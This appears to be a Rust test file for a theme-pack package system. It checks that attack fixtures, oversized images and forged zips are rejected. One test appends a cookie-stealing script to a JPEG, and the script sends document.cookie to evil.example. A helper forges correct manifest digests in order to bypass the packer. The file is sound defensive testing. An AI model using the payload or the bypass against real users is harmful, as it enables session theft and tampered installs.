//! Theme packs: the example packs build and extract; every attack-fixture case is rejected,
//! both by `rwp pack` (Package::pack_dir) and by the installer path when an attacker
//! hand-crafts the zip with correct digests to skip the packer.

use runewatt_pkg::theme_pack::ThemePackContent;
use runewatt_pkg::{Manifest, Package, PackageLimits, sha256_digest};
use std::collections::BTreeMap;
use std::io::{Cursor, Write};
use std::path::{Path, PathBuf};

fn themes_dir() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../plugins/themes")
}

fn read_tree(root: &Path, dir: &Path, out: &mut BTreeMap<String, Vec<u8>>) {
    for e in std::fs::read_dir(dir).unwrap() {
        let p = e.unwrap().path();
        if p.is_dir() {
            read_tree(root, &p, out);
        } else {
            let rel = p.strip_prefix(root).unwrap().to_string_lossy().replace('\\', "/");
            out.insert(rel, std::fs::read(&p).unwrap());
        }
    }
}

/// What an attacker would do: pin the right digests by hand and zip it, skipping `rwp pack`.
fn hand_crafted_zip(dir: &Path) -> Vec<u8> {
    let mut files = BTreeMap::new();
    read_tree(dir, dir, &mut files);
    let manifest_raw = files.remove("runewatt-plugin.json").unwrap();
    let mut manifest: serde_json::Value = serde_json::from_slice(&manifest_raw).unwrap();
    let pins: serde_json::Map<String, serde_json::Value> =
        files.iter().map(|(k, v)| (k.clone(), serde_json::Value::String(sha256_digest(v)))).collect();
    manifest["files"] = serde_json::Value::Object(pins);
    zip_of(&serde_json::to_vec(&manifest).unwrap(), &files)
}

fn zip_of(manifest: &[u8], files: &BTreeMap<String, Vec<u8>>) -> Vec<u8> {
    let mut w = zip::ZipWriter::new(Cursor::new(Vec::new()));
    let o = zip::write::SimpleFileOptions::default();
    w.start_file("runewatt-plugin.json", o).unwrap();
    w.write_all(manifest).unwrap();
    for (k, v) in files {
        w.start_file(k.as_str(), o).unwrap();
        w.write_all(v).unwrap();
    }
    w.finish().unwrap().into_inner()
}

#[test]
fn example_packs_build_extract_and_reencode() {
    for (name, themes, templates) in [("neon-arcade", 2, 1), ("linen", 2, 1)] {
        let pkg = Package::pack_dir(themes_dir().join(name).join("pkg")).unwrap_or_else(|e| panic!("{name}: {e}"));
        assert!(pkg.manifest().is_theme_pack());
        let bytes = pkg.to_bytes().unwrap();
        let back = Package::from_bytes(&bytes, &PackageLimits::default()).unwrap();
        let c = ThemePackContent::extract(&back).unwrap();
        assert_eq!((c.themes.len(), c.templates.len()), (themes, templates), "{name}");
        // Image references now point at re-encoded asset ids, never at pack paths.
        for t in &c.themes {
            if let Some(a) = t.pointer("/background/asset").and_then(|v| v.as_str()) {
                let id = a.strip_prefix("asset:").expect("rewritten to an asset id");
                assert!(c.images.contains_key(id));
            }
        }
        for img in c.images.values() {
            assert!(matches!(img.content_type, "image/png" | "image/jpeg"));
        }
    }
}

#[test]
fn app_theme_packs_build_and_extract() {
    let mut seen = 0;
    for e in std::fs::read_dir(themes_dir()).unwrap() {
        let dir = e.unwrap().path().join("pkg");
        if !dir.join("app-themes").is_dir() {
            continue;
        }
        let name = dir.parent().unwrap().file_name().unwrap().to_string_lossy().to_string();
        let pkg = Package::pack_dir(&dir).unwrap_or_else(|e| panic!("{name}: {e}"));
        let back = Package::from_bytes(&pkg.to_bytes().unwrap(), &PackageLimits::default()).unwrap();
        let c = ThemePackContent::extract(&back).unwrap_or_else(|e| panic!("{name}: {e}"));
        assert_eq!(c.app_themes.len(), back.manifest().app_themes.len(), "{name}");
        assert!(back.manifest().capabilities.is_empty(), "{name}: theme packs need no permissions");
        let summary = runewatt_pkg::theme_pack::summary(&back).unwrap();
        assert_eq!(summary.app_themes.len(), c.app_themes.len(), "{name}");
        // Template image cards end up naming the pack's own re-encoded artwork.
        for t in &c.templates {
            for a in runewatt_pkg::dashboard::card_assets(t) {
                let id = a.strip_prefix("asset:").unwrap_or_else(|| panic!("{name}: {a} was not rewritten"));
                assert!(c.artwork.iter().any(|(_, x)| x == id), "{name}: {a} is not the pack's artwork");
            }
        }
        seen += 1;
    }
    assert!(seen >= 15, "expected the app-theme packs in {}", themes_dir().display());
}

#[test]
fn every_attack_case_is_rejected() {
    let cases = themes_dir().join("attack-fixture/cases");
    let mut names: Vec<PathBuf> = std::fs::read_dir(&cases).unwrap().map(|e| e.unwrap().path()).collect();
    names.sort();
    assert!(names.len() >= 19, "expected the attack cases in {}", cases.display());
    for dir in names {
        let name = dir.file_name().unwrap().to_string_lossy().to_string();
        // 1. The packer refuses it.
        let packed = Package::pack_dir(&dir).and_then(|p| ThemePackContent::extract(&p).map(|_| ()));
        assert!(packed.is_err(), "{name}: rwp pack should refuse it");
        // 2. A hand-crafted zip with correct digests is refused at install/extract.
        let bytes = hand_crafted_zip(&dir);
        let installed = Package::from_bytes(&bytes, &PackageLimits::default())
            .and_then(|p| ThemePackContent::extract(&p).map(|_| ()));
        assert!(installed.is_err(), "{name}: install should refuse a hand-crafted zip");
        eprintln!("{name}: {}", installed.unwrap_err());
    }
}

#[test]
fn oversized_image_file_is_rejected() {
    // Generated here rather than committed: a > 4 MiB image (random bytes after a PNG
    // signature are enough; the size cap fires before any decoding).
    let dir = themes_dir().join("linen/pkg");
    let mut files = BTreeMap::new();
    read_tree(&dir, &dir, &mut files);
    let manifest_raw = files.remove("runewatt-plugin.json").unwrap();
    let mut big = b"\x89PNG\r\n\x1a\n".to_vec();
    big.resize(5 << 20, 7);
    files.insert("assets/huge.png".into(), big);
    let mut m: serde_json::Value = serde_json::from_slice(&manifest_raw).unwrap();
    m["files"] = serde_json::Value::Object(files.iter().map(|(k, v)| (k.clone(), sha256_digest(v).into())).collect());
    let err =
        Package::from_bytes(&zip_of(&serde_json::to_vec(&m).unwrap(), &files), &PackageLimits::default()).unwrap_err();
    assert!(err.to_string().contains("4 MiB"), "{err}");
}

#[test]
fn polyglot_payload_is_stripped_by_reencoding() {
    let dir = themes_dir().join("neon-arcade/pkg");
    let mut files = BTreeMap::new();
    read_tree(&dir, &dir, &mut files);
    files.remove("runewatt-plugin.json");
    let jpg = files.get_mut("assets/skyline.jpg").unwrap();
    jpg.extend_from_slice(b"<html><script>fetch('//evil.example/?c='+document.cookie)</script></html>");
    let manifest: Manifest = serde_json::from_slice(&std::fs::read(dir.join("runewatt-plugin.json")).unwrap()).unwrap();
    let pkg = Package::build(manifest, files).unwrap();
    let c = ThemePackContent::extract(&pkg).unwrap();
    for img in c.images.values() {
        assert!(!img.bytes.windows(7).any(|w| w == b"<script"), "payload survived re-encoding");
    }
}

#[test]
fn plugin_manifests_are_unchanged() {
    // Adding `kind` must not change existing plugin packages' identity: `kind` is omitted
    // when it's the default.
    let m: Manifest = serde_json::from_value(serde_json::json!({
        "manifest_version": 1, "id": "io.x.y", "name": "Y", "version": "1.0.0", "api": "0.1.0", "domains": ["y"]
    }))
    .unwrap();
    let s = serde_json::to_string(&m).unwrap();
    assert!(!s.contains("kind") && !s.contains("themes") && !s.contains("templates"), "{s}");
}
